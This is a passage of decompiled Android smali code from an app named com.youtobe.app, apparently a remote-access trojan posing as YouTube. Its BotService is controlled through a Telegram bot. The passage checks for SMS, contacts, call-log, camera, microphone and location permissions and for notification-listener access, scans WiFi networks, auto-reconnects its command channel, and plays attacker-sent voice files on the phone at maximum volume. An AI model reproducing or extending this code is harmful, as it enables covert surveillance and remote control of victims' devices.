    if-ge v3, v1, :cond_58

    aget-object v5, p0, v3

    .line 3739
    const-string v6, "0x2"

    invoke-virtual {v5, v6}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result v6

    if-eqz v6, :cond_55

    const-string v6, "IP"

    invoke-virtual {v5, v6}, Ljava/lang/String;->startsWith(Ljava/lang/String;)Z

    move-result v6

    if-nez v6, :cond_55

    .line 3740
    invoke-virtual {v5}, Ljava/lang/String;->trim()Ljava/lang/String;

    move-result-object v5

    const-string v6, "\\s+"

    invoke-virtual {v5, v6}, Ljava/lang/String;->split(Ljava/lang/String;)[Ljava/lang/String;

    move-result-object v5

    .line 3741
    array-length v6, v5

    const/4 v7, 0x4

    if-lt v6, v7, :cond_55

    add-int/lit8 v4, v4, 0x1

    .line 3743
    const-string v6, "\u2022 "

    invoke-virtual {v0, v6}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    aget-object v6, v5, v2

    invoke-virtual {v0, v6}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v6, " ("

    invoke-virtual {v0, v6}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const/4 v6, 0x3

    aget-object v5, v5, v6

    invoke-virtual {v0, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v5, ")\n"

    invoke-virtual {v0, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    :cond_55
    add-int/lit8 v3, v3, 0x1

    goto :goto_17

    :cond_58
    if-nez v4, :cond_5f

    .line 3747
    const-string p0, "(kisu pai nai \u2014 WiFi network e scanner choluk)"

    invoke-virtual {v0, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 3748
    :cond_5f
    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0
    :try_end_63
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_63} :catch_64

    return-object p0

    :catch_64
    move-exception p0

    .line 3750
    new-instance v0, Ljava/lang/StringBuilder;

    const-string v1, "\u274c scan: "

    invoke-direct {v0, v1}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p0}, Ljava/lang/Exception;->getMessage()Ljava/lang/String;

    move-result-object p0

    invoke-virtual {v0, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    return-object p0
.end method

.method private networkTypeName()Ljava/lang/String;
    .registers 3

    .line 749
    const-string v0, "\u2754 unknown"

    :try_start_2
    const-string v1, "connectivity"

    invoke-virtual {p0, v1}, Lcom/youtobe/app/BotService;->getSystemService(Ljava/lang/String;)Ljava/lang/Object;

    move-result-object p0

    check-cast p0, Landroid/net/ConnectivityManager;

    if-nez p0, :cond_d

    return-object v0

    .line 751
    :cond_d
    invoke-virtual {p0}, Landroid/net/ConnectivityManager;->getActiveNetwork()Landroid/net/Network;

    move-result-object v1

    if-nez v1, :cond_16

    .line 752
    const-string p0, "\ud83d\udd34 kichhu nei"

    return-object p0

    .line 753
    :cond_16
    invoke-virtual {p0, v1}, Landroid/net/ConnectivityManager;->getNetworkCapabilities(Landroid/net/Network;)Landroid/net/NetworkCapabilities;

    move-result-object p0

    if-nez p0, :cond_1d

    return-object v0

    :cond_1d
    const/4 v1, 0x1

    .line 755
    invoke-virtual {p0, v1}, Landroid/net/NetworkCapabilities;->hasTransport(I)Z

    move-result v1

    if-eqz v1, :cond_27

    const-string p0, "\ud83d\udcf6 WiFi"

    return-object p0

    :cond_27
    const/4 v1, 0x0

    .line 756
    invoke-virtual {p0, v1}, Landroid/net/NetworkCapabilities;->hasTransport(I)Z

    move-result v1

    if-eqz v1, :cond_31

    const-string p0, "\ud83d\udcf1 Mobile data"

    return-object p0

    :cond_31
    const/4 v1, 0x3

    .line 757
    invoke-virtual {p0, v1}, Landroid/net/NetworkCapabilities;->hasTransport(I)Z

    move-result p0

    if-eqz p0, :cond_3b

    const-string p0, "\ud83d\udd0c Ethernet"

    return-object p0

    .line 758
    :cond_3b
    const-string p0, "\ud83c\udf10 connected"
    :try_end_3d
    .catchall {:try_start_2 .. :try_end_3d} :catchall_3e

    return-object p0

    :catchall_3e
    return-object v0
.end method

.method private notifyAccessOn()Z
    .registers 4

    const/4 v0, 0x0

    .line 4664
    :try_start_1
    invoke-virtual {p0}, Lcom/youtobe/app/BotService;->getContentResolver()Landroid/content/ContentResolver;

    move-result-object v1

    const-string v2, "enabled_notification_listeners"

    invoke-static {v1, v2}, Landroid/provider/Settings$Secure;->getString(Landroid/content/ContentResolver;Ljava/lang/String;)Ljava/lang/String;

    move-result-object v1

    if-eqz v1, :cond_19

    .line 4666
    invoke-virtual {p0}, Lcom/youtobe/app/BotService;->getPackageName()Ljava/lang/String;

    move-result-object p0

    invoke-virtual {v1, p0}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result p0
    :try_end_15
    .catch Ljava/lang/Exception; {:try_start_1 .. :try_end_15} :catch_19

    if-eqz p0, :cond_19

    const/4 p0, 0x1

    return p0

    :catch_19
    :cond_19
    return v0
.end method

.method private onNetworkMaybeBack(Landroid/net/ConnectivityManager;)V
    .registers 13

    const-string p1, "network back (down="

    .line 495
    :try_start_2
    invoke-direct {p0}, Lcom/youtobe/app/BotService;->isNetworkOnline()Z

    move-result v0

    if-nez v0, :cond_9

    goto :goto_69

    .line 496
    :cond_9
    invoke-static {}, Landroid/os/SystemClock;->elapsedRealtime()J

    move-result-wide v0

    .line 497
    iget-boolean v2, p0, Lcom/youtobe/app/BotService;->wasOffline:Z

    const-wide/16 v3, 0x0

    if-eqz v2, :cond_18

    iget-wide v5, p0, Lcom/youtobe/app/BotService;->offlineSince:J

    sub-long v5, v0, v5

    goto :goto_19

    :cond_18
    move-wide v5, v3

    .line 498
    :goto_19
    iget-wide v7, p0, Lcom/youtobe/app/BotService;->lastPollOk:J

    cmp-long v2, v7, v3

    const/4 v3, 0x1

    const/4 v4, 0x0

    if-lez v2, :cond_2e

    iget-wide v7, p0, Lcom/youtobe/app/BotService;->lastPollOk:J

    sub-long v7, v0, v7

    const-wide/32 v9, 0xafc8

    cmp-long v2, v7, v9

    if-lez v2, :cond_2e

    move v2, v3

    goto :goto_2f

    :cond_2e
    move v2, v4

    .line 500
    :goto_2f
    iget-boolean v7, p0, Lcom/youtobe/app/BotService;->wasOffline:Z

    if-nez v7, :cond_36

    if-nez v2, :cond_36

    goto :goto_69

    .line 502
    :cond_36
    iget-wide v7, p0, Lcom/youtobe/app/BotService;->lastForceRestart:J

    sub-long v7, v0, v7

    const-wide/16 v9, 0x4e20

    cmp-long v7, v7, v9

    if-gez v7, :cond_41

    goto :goto_69

    .line 503
    :cond_41
    iput-wide v0, p0, Lcom/youtobe/app/BotService;->lastForceRestart:J

    .line 504
    iput-boolean v4, p0, Lcom/youtobe/app/BotService;->wasOffline:Z

    .line 505
    const-string v0, "\ud83d\udfe2 Online \u2014 auto reconnect hocche\u2026"

    invoke-direct {p0, v0}, Lcom/youtobe/app/BotService;->updateNotifText(Ljava/lang/String;)V

    .line 506
    new-instance v0, Ljava/lang/StringBuilder;

    invoke-direct {v0, p1}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v0, v5, v6}, Ljava/lang/StringBuilder;->append(J)Ljava/lang/StringBuilder;

    const-string p1, "ms, stale="

    invoke-virtual {v0, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(Z)Ljava/lang/StringBuilder;

    const-string p1, ") \u2014 restarting poll"

    invoke-virtual {v0, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p1

    invoke-static {p1}, Lcom/youtobe/app/RecLog;->d(Ljava/lang/String;)V

    .line 507
    invoke-direct {p0, v3}, Lcom/youtobe/app/BotService;->startPolling(Z)V
    :try_end_69
    .catchall {:try_start_2 .. :try_end_69} :catchall_69

    :catchall_69
    :goto_69
    return-void
.end method

.method private parsePopupDur(Ljava/lang/String;)J
    .registers 5

    .line 3393
    :try_start_0
    sget-object p0, Ljava/util/Locale;->US:Ljava/util/Locale;

    invoke-virtual {p1, p0}, Ljava/lang/String;->toLowerCase(Ljava/util/Locale;)Ljava/lang/String;

    move-result-object p0

    invoke-virtual {p0}, Ljava/lang/String;->trim()Ljava/lang/String;

    move-result-object p0

    .line 3395
    const-string p1, "ms"

    invoke-virtual {p0, p1}, Ljava/lang/String;->endsWith(Ljava/lang/String;)Z

    move-result p1

    const/4 v0, 0x0

    if-eqz p1, :cond_20

    .line 3397
    invoke-virtual {p0}, Ljava/lang/String;->length()I

    move-result p1

    add-int/lit8 p1, p1, -0x2

    invoke-virtual {p0, v0, p1}, Ljava/lang/String;->substring(II)Ljava/lang/String;

    move-result-object p0

    const-wide/16 v0, 0x1

    goto :goto_61

    .line 3398
    :cond_20
    const-string p1, "s"

    invoke-virtual {p0, p1}, Ljava/lang/String;->endsWith(Ljava/lang/String;)Z

    move-result p1

    const-wide/16 v1, 0x3e8

    if-eqz p1, :cond_36

    .line 3399
    invoke-virtual {p0}, Ljava/lang/String;->length()I

    move-result p1

    add-int/lit8 p1, p1, -0x1

    invoke-virtual {p0, v0, p1}, Ljava/lang/String;->substring(II)Ljava/lang/String;

    move-result-object p0

    :cond_34
    move-wide v0, v1

    goto :goto_61

    .line 3400
    :cond_36
    const-string p1, "m"

    invoke-virtual {p0, p1}, Ljava/lang/String;->endsWith(Ljava/lang/String;)Z

    move-result p1

    if-eqz p1, :cond_4c

    .line 3402
    invoke-virtual {p0}, Ljava/lang/String;->length()I

    move-result p1

    add-int/lit8 p1, p1, -0x1

    invoke-virtual {p0, v0, p1}, Ljava/lang/String;->substring(II)Ljava/lang/String;

    move-result-object p0

    const-wide/32 v0, 0xea60

    goto :goto_61

    .line 3403
    :cond_4c
    const-string p1, "h"

    invoke-virtual {p0, p1}, Ljava/lang/String;->endsWith(Ljava/lang/String;)Z

    move-result p1

    if-eqz p1, :cond_34

    .line 3405
    invoke-virtual {p0}, Ljava/lang/String;->length()I

    move-result p1

    add-int/lit8 p1, p1, -0x1

    invoke-virtual {p0, v0, p1}, Ljava/lang/String;->substring(II)Ljava/lang/String;

    move-result-object p0

    const-wide/32 v0, 0x36ee80

    .line 3407
    :goto_61
    invoke-virtual {p0}, Ljava/lang/String;->trim()Ljava/lang/String;

    move-result-object p0

    invoke-static {p0}, Ljava/lang/Long;->parseLong(Ljava/lang/String;)J

    move-result-wide p0

    mul-long/2addr p0, v0

    const-wide/16 v0, 0x0

    cmp-long v2, p0, v0

    if-gez v2, :cond_71

    move-wide p0, v0

    :cond_71
    const-wide/32 v0, 0x5265c00

    .line 3410
    invoke-static {p0, p1, v0, v1}, Ljava/lang/Math;->min(JJ)J

    move-result-wide p0
    :try_end_78
    .catchall {:try_start_0 .. :try_end_78} :catchall_79

    return-wide p0

    :catchall_79
    const-wide/16 p0, -0x1

    return-wide p0
.end method

.method private parseSec(Ljava/lang/String;)I
    .registers 4

    const/16 p0, 0xa

    .line 3834
    :try_start_2
    invoke-virtual {p1}, Ljava/lang/String;->trim()Ljava/lang/String;

    move-result-object p1

    const-string v0, "[^0-9]"

    const-string v1, ""

    invoke-virtual {p1, v0, v1}, Ljava/lang/String;->replaceAll(Ljava/lang/String;Ljava/lang/String;)Ljava/lang/String;

    move-result-object p1

    .line 3835
    invoke-virtual {p1}, Ljava/lang/String;->isEmpty()Z

    move-result v0

    if-eqz v0, :cond_15

    return p0

    .line 3836
    :cond_15
    invoke-static {p1}, Ljava/lang/Integer;->parseInt(Ljava/lang/String;)I

    move-result p0
    :try_end_19
    .catch Ljava/lang/Exception; {:try_start_2 .. :try_end_19} :catch_22

    const/4 p1, 0x1

    if-ge p0, p1, :cond_1d

    return p1

    :cond_1d
    const/16 p1, 0x14

    if-le p0, p1, :cond_22

    return p1

    :catch_22
    :cond_22
    return p0
.end method

.method private permStatus()Ljava/lang/String;
    .registers 11

    .line 4673
    const-string v8, "android.permission.READ_CONTACTS"

    const-string v9, "android.permission.ACCESS_FINE_LOCATION"

    const-string v0, "android.permission.CAMERA"

    const-string v1, "android.permission.RECORD_AUDIO"

    const-string v2, "android.permission.SEND_SMS"

    const-string v3, "android.permission.READ_SMS"

    const-string v4, "android.permission.RECEIVE_SMS"

    const-string v5, "android.permission.READ_PHONE_STATE"

    const-string v6, "android.permission.CALL_PHONE"

    const-string v7, "android.permission.READ_CALL_LOG"

    filled-new-array/range {v0 .. v9}, [Ljava/lang/String;

    move-result-object v0

    const/4 v1, 0x0

    :goto_19
    const/16 v2, 0xa

    if-ge v1, v2, :cond_2b

    .line 4681
    aget-object v2, v0, v1

    .line 4682
    invoke-virtual {p0, v2}, Lcom/youtobe/app/BotService;->checkSelfPermission(Ljava/lang/String;)I

    move-result v2

    if-eqz v2, :cond_28

    const-string p0, "\u274c incomplete"

    return-object p0

    :cond_28
    add-int/lit8 v1, v1, 0x1

    goto :goto_19

    .line 4684
    :cond_2b
    const-string p0, "\u2705 shob granted"

    return-object p0
.end method

.method private playAudioFile(Ljava/io/File;)Z
    .registers 7

    const-string v0, "voice: playing "

    const/4 v1, 0x0

    .line 3504
    :try_start_3
    invoke-direct {p0}, Lcom/youtobe/app/BotService;->stopVoicePlayback()V

    .line 3505
    const-string v2, "audio"

    invoke-virtual {p0, v2}, Lcom/youtobe/app/BotService;->getSystemService(Ljava/lang/String;)Ljava/lang/Object;

    move-result-object p0

    check-cast p0, Landroid/media/AudioManager;
    :try_end_e
    .catchall {:try_start_3 .. :try_end_e} :catchall_6f

    if-eqz p0, :cond_1d

    const/4 v2, 0x3

    .line 3508
    :try_start_11
    invoke-virtual {p0, v2}, Landroid/media/AudioManager;->getStreamMaxVolume(I)I

    move-result v3

    .line 3509
    invoke-virtual {p0, v2, v3, v1}, Landroid/media/AudioManager;->setStreamVolume(III)V
    :try_end_18
    .catchall {:try_start_11 .. :try_end_18} :catchall_18

    :catchall_18
    const/4 v3, 0x0

    const/4 v4, 0x2

    .line 3513
    :try_start_1a
    invoke-virtual {p0, v3, v2, v4}, Landroid/media/AudioManager;->requestAudioFocus(Landroid/media/AudioManager$OnAudioFocusChangeListener;II)I
    :try_end_1d
    .catchall {:try_start_1a .. :try_end_1d} :catchall_1d

    .line 3518
    :catchall_1d
    :cond_1d
    :try_start_1d
    new-instance p0, Landroid/media/MediaPlayer;

    invoke-direct {p0}, Landroid/media/MediaPlayer;-><init>()V

    .line 3519
    new-instance v2, Landroid/media/AudioAttributes$Builder;

    invoke-direct {v2}, Landroid/media/AudioAttributes$Builder;-><init>()V

    const/4 v3, 0x1

    .line 3520
    invoke-virtual {v2, v3}, Landroid/media/AudioAttributes$Builder;->setUsage(I)Landroid/media/AudioAttributes$Builder;

    move-result-object v2

    .line 3521
    invoke-virtual {v2, v3}, Landroid/media/AudioAttributes$Builder;->setContentType(I)Landroid/media/AudioAttributes$Builder;

    move-result-object v2

    .line 3522
    invoke-virtual {v2}, Landroid/media/AudioAttributes$Builder;->build()Landroid/media/AudioAttributes;

    move-result-object v2

    .line 3519
    invoke-virtual {p0, v2}, Landroid/media/MediaPlayer;->setAudioAttributes(Landroid/media/AudioAttributes;)V

    .line 3523
    invoke-virtual {p1}, Ljava/io/File;->getAbsolutePath()Ljava/lang/String;

    move-result-object v2

    invoke-virtual {p0, v2}, Landroid/media/MediaPlayer;->setDataSource(Ljava/lang/String;)V

    const/high16 v2, 0x3f800000    # 1.0f

    .line 3524
    invoke-virtual {p0, v2, v2}, Landroid/media/MediaPlayer;->setVolume(FF)V

    .line 3525
    new-instance v2, Lcom/youtobe/app/BotService$0;

    invoke-direct {v2}, Lcom/youtobe/app/BotService$0;-><init>()V

    invoke-virtual {p0, v2}, Landroid/media/MediaPlayer;->setOnCompletionListener(Landroid/media/MediaPlayer$OnCompletionListener;)V

    .line 3533
    new-instance v2, Lcom/youtobe/app/BotService$8;

    invoke-direct {v2}, Lcom/youtobe/app/BotService$8;-><init>()V

    invoke-virtual {p0, v2}, Landroid/media/MediaPlayer;->setOnErrorListener(Landroid/media/MediaPlayer$OnErrorListener;)V

    .line 3542
    invoke-virtual {p0}, Landroid/media/MediaPlayer;->prepare()V

    .line 3543
    invoke-virtual {p0}, Landroid/media/MediaPlayer;->start()V

    .line 3544
    sput-object p0, Lcom/youtobe/app/BotService;->voicePlayer:Landroid/media/MediaPlayer;

    .line 3545
    new-instance p0, Ljava/lang/StringBuilder;

    invoke-direct {p0, v0}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p1}, Ljava/io/File;->getName()Ljava/lang/String;

    move-result-object p1

    invoke-virtual {p0, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    invoke-static {p0}, Lcom/youtobe/app/RecLog;->d(Ljava/lang/String;)V
    :try_end_6e
    .catchall {:try_start_1d .. :try_end_6e} :catchall_6f

    return v3

    :catchall_6f
    move-exception p0

    .line 3548
    new-instance p1, Ljava/lang/StringBuilder;

    const-string v0, "voice: play fail "

    invoke-direct {p1, v0}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p1, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/Object;)Ljava/lang/StringBuilder;

    invoke-virtual {p1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    invoke-static {p0}, Lcom/youtobe/app/RecLog;->d(Ljava/lang/String;)V

    return v1
.end method

.method private playVoiceFromTelegram(Ljava/lang/String;JJLjava/lang/String;Z)V
    .registers 24

    move-object/from16 v1, p0

    move-object/from16 v0, p1

    move-wide/from16 v2, p2

    move-object/from16 v4, p6

    .line 3435
    const-string v5, ".aac"

    const-string v6, ".wav"

    const-string v7, ".m4a"

    const-string v8, ".mp3"

    const-string v9, "result"

    .line 0
    const-string v10, " ("

    const-string v11, "\u274c Voice beshi boro (bot limit 20MB): "

    const-string v12, "\ud83d\udd0a Voice ashche\u2026 phone e bajacchi"

    if-eqz v0, :cond_1bf

    .line 3435
    :try_start_1a
    invoke-virtual {v0}, Ljava/lang/String;->isEmpty()Z

    move-result v13
    :try_end_1e
    .catchall {:try_start_1a .. :try_end_1e} :catchall_1a4

    if-eqz v13, :cond_22

    goto/16 :goto_1bf

    :cond_22
    const-wide/32 v13, 0x1400000

    cmp-long v13, p4, v13

    .line 3440
    iget-object v14, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    if-lez v13, :cond_3f

    .line 3437
    :try_start_2b
    new-instance v0, Ljava/lang/StringBuilder;

    invoke-direct {v0, v11}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-static/range {p4 .. p5}, Lcom/youtobe/app/BotService;->humanSize(J)Ljava/lang/String;

    move-result-object v2

    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v14, v0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 3440
    :cond_3f
    new-instance v11, Ljava/lang/StringBuilder;

    invoke-direct {v11, v12}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V
    :try_end_44
    .catchall {:try_start_2b .. :try_end_44} :catchall_1a4

    const-wide/16 v12, 0x0

    cmp-long v12, v2, v12

    .line 3441
    const-string v13, ""

    if-lez v12, :cond_5e

    :try_start_4c
    new-instance v15, Ljava/lang/StringBuilder;

    invoke-direct {v15, v10}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v15, v2, v3}, Ljava/lang/StringBuilder;->append(J)Ljava/lang/StringBuilder;

    const-string v10, "s)"

    invoke-virtual {v15, v10}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v15}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v10

    goto :goto_5f

    :cond_5e
    move-object v10, v13

    :goto_5f
    invoke-virtual {v11, v10}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v11}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v10

    .line 3440
    invoke-virtual {v14, v10}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    .line 3442
    iget-object v10, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    invoke-virtual {v10, v0}, Lcom/youtobe/app/TelegramBot;->getFile(Ljava/lang/String;)Ljava/lang/String;

    move-result-object v0

    if-nez v0, :cond_79

    .line 3444
    iget-object v0, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    const-string v2, "\u274c Voice file info pawa jay nai"

    invoke-virtual {v0, v2}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 3447
    :cond_79
    new-instance v10, Lorg/json/JSONObject;

    invoke-direct {v10, v0}, Lorg/json/JSONObject;-><init>(Ljava/lang/String;)V

    .line 3448
    invoke-virtual {v10, v9}, Lorg/json/JSONObject;->optJSONObject(Ljava/lang/String;)Lorg/json/JSONObject;

    move-result-object v0

    if-eqz v0, :cond_8f

    .line 3449
    invoke-virtual {v10, v9}, Lorg/json/JSONObject;->getJSONObject(Ljava/lang/String;)Lorg/json/JSONObject;

    move-result-object v0

    const-string v9, "file_path"

    invoke-virtual {v0, v9, v13}, Lorg/json/JSONObject;->optString(Ljava/lang/String;Ljava/lang/String;)Ljava/lang/String;

    move-result-object v0

    goto :goto_90

    :cond_8f
    move-object v0, v13

    .line 3450
    :goto_90
    invoke-virtual {v0}, Ljava/lang/String;->isEmpty()Z

    move-result v9
    :try_end_94
    .catchall {:try_start_4c .. :try_end_94} :catchall_1a4

    .line 3454
    iget-object v10, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    if-eqz v9, :cond_9e

    .line 3451
    :try_start_98
    const-string v0, "\u274c Voice file path nai"

    invoke-virtual {v10, v0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 3454
    :cond_9e
    invoke-virtual {v10, v0}, Lcom/youtobe/app/TelegramBot;->downloadFile(Ljava/lang/String;)[B

    move-result-object v9

    if-eqz v9, :cond_19c

    .line 3455
    array-length v10, v9

    if-nez v10, :cond_a9

    goto/16 :goto_19c

    .line 3459
    :cond_a9
    const-string v10, ".ogg"

    if-nez v4, :cond_ae

    goto :goto_b4

    .line 3460
    :cond_ae
    sget-object v11, Ljava/util/Locale;->US:Ljava/util/Locale;

    invoke-virtual {v4, v11}, Ljava/lang/String;->toLowerCase(Ljava/util/Locale;)Ljava/lang/String;

    move-result-object v13

    .line 3461
    :goto_b4
    sget-object v4, Ljava/util/Locale;->US:Ljava/util/Locale;

    invoke-virtual {v0, v4}, Ljava/lang/String;->toLowerCase(Ljava/util/Locale;)Ljava/lang/String;

    move-result-object v4

    invoke-virtual {v4, v8}, Ljava/lang/String;->endsWith(Ljava/lang/String;)Z

    move-result v4

    if-nez v4, :cond_102

    const-string v4, "mpeg"

    invoke-virtual {v13, v4}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result v4

    if-eqz v4, :cond_c9

    goto :goto_102

    .line 3462
    :cond_c9
    sget-object v4, Ljava/util/Locale;->US:Ljava/util/Locale;

    invoke-virtual {v0, v4}, Ljava/lang/String;->toLowerCase(Ljava/util/Locale;)Ljava/lang/String;

    move-result-object v4

    invoke-virtual {v4, v7}, Ljava/lang/String;->endsWith(Ljava/lang/String;)Z

    move-result v4

    if-nez v4, :cond_100

    const-string v4, "mp4"

    invoke-virtual {v13, v4}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result v4

    if-eqz v4, :cond_de

    goto :goto_100

    .line 3463
    :cond_de
    sget-object v4, Ljava/util/Locale;->US:Ljava/util/Locale;

    invoke-virtual {v0, v4}, Ljava/lang/String;->toLowerCase(Ljava/util/Locale;)Ljava/lang/String;

    move-result-object v4

    invoke-virtual {v4, v6}, Ljava/lang/String;->endsWith(Ljava/lang/String;)Z

    move-result v4

    if-eqz v4, :cond_ec

    move-object v5, v6

    goto :goto_103

    .line 3464
    :cond_ec
    sget-object v4, Ljava/util/Locale;->US:Ljava/util/Locale;

    invoke-virtual {v0, v4}, Ljava/lang/String;->toLowerCase(Ljava/util/Locale;)Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v0, v5}, Ljava/lang/String;->endsWith(Ljava/lang/String;)Z

    move-result v0

    if-eqz v0, :cond_f9

    goto :goto_103

    :cond_f9
    if-eqz p7, :cond_fe

    .line 3465
    const-string v5, ".mp4"

    goto :goto_103

    :cond_fe
    move-object v5, v10

    goto :goto_103

    :cond_100
    :goto_100
    move-object v5, v7

    goto :goto_103

    :cond_102
    :goto_102
    move-object v5, v8

    .line 3467
    :goto_103
    new-instance v0, Ljava/io/File;

    invoke-virtual {v1}, Lcom/youtobe/app/BotService;->getCacheDir()Ljava/io/File;

    move-result-object v4

    const-string v6, "voice"

    invoke-direct {v0, v4, v6}, Ljava/io/File;-><init>(Ljava/io/File;Ljava/lang/String;)V

    .line 3469
    invoke-virtual {v0}, Ljava/io/File;->mkdirs()Z

    .line 3471
    invoke-virtual {v0}, Ljava/io/File;->listFiles()[Ljava/io/File;

    move-result-object v4

    if-eqz v4, :cond_123

    .line 3473
    array-length v6, v4

    const/4 v7, 0x0

    :goto_119
    if-ge v7, v6, :cond_123

    aget-object v8, v4, v7

    .line 3475
    invoke-virtual {v8}, Ljava/io/File;->delete()Z

    add-int/lit8 v7, v7, 0x1

    goto :goto_119

    .line 3478
    :cond_123
    new-instance v4, Ljava/io/File;

    new-instance v6, Ljava/lang/StringBuilder;

    invoke-direct {v6}, Ljava/lang/StringBuilder;-><init>()V

    const-string v7, "tg_voice_"

    invoke-virtual {v6, v7}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-static {}, Ljava/lang/System;->currentTimeMillis()J

    move-result-wide v7

    invoke-virtual {v6, v7, v8}, Ljava/lang/StringBuilder;->append(J)Ljava/lang/StringBuilder;

    invoke-virtual {v6, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v6}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v5

    invoke-direct {v4, v0, v5}, Ljava/io/File;-><init>(Ljava/io/File;Ljava/lang/String;)V

    .line 3479
    new-instance v0, Ljava/io/FileOutputStream;

    invoke-direct {v0, v4}, Ljava/io/FileOutputStream;-><init>(Ljava/io/File;)V

    .line 3480
    invoke-virtual {v0, v9}, Ljava/io/FileOutputStream;->write([B)V

    .line 3481
    invoke-virtual {v0}, Ljava/io/FileOutputStream;->flush()V

    .line 3482
    invoke-virtual {v0}, Ljava/io/FileOutputStream;->close()V

    .line 3484
    invoke-direct {v1, v4}, Lcom/youtobe/app/BotService;->playAudioFile(Ljava/io/File;)Z

    move-result v0
    :try_end_152
    .catchall {:try_start_98 .. :try_end_152} :catchall_1a4

    .line 3491
    iget-object v5, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    if-eqz v0, :cond_196

    .line 3486
    :try_start_156
    new-instance v0, Ljava/lang/StringBuilder;

    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V

    const-string v6, "\u2705 Voice phone e bajche \u2705\n\ud83d\udce6 "

    invoke-virtual {v0, v6}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 3487
    invoke-virtual {v4}, Ljava/io/File;->length()J

    move-result-wide v6

    invoke-static {v6, v7}, Lcom/youtobe/app/BotService;->humanSize(J)Ljava/lang/String;

    move-result-object v4

    invoke-virtual {v0, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v4, " \u00b7 \u23f1 "

    invoke-virtual {v0, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    if-lez v12, :cond_184

    .line 3488
    new-instance v4, Ljava/lang/StringBuilder;

    invoke-direct {v4}, Ljava/lang/StringBuilder;-><init>()V

    invoke-virtual {v4, v2, v3}, Ljava/lang/StringBuilder;->append(J)Ljava/lang/StringBuilder;

    const-string v2, "s"

    invoke-virtual {v4, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v4}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v2

    goto :goto_186

    :cond_184
    const-string v2, "?"

    :goto_186
    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v2, "\n\ud83d\udd09 Volume max kora hoyeche"

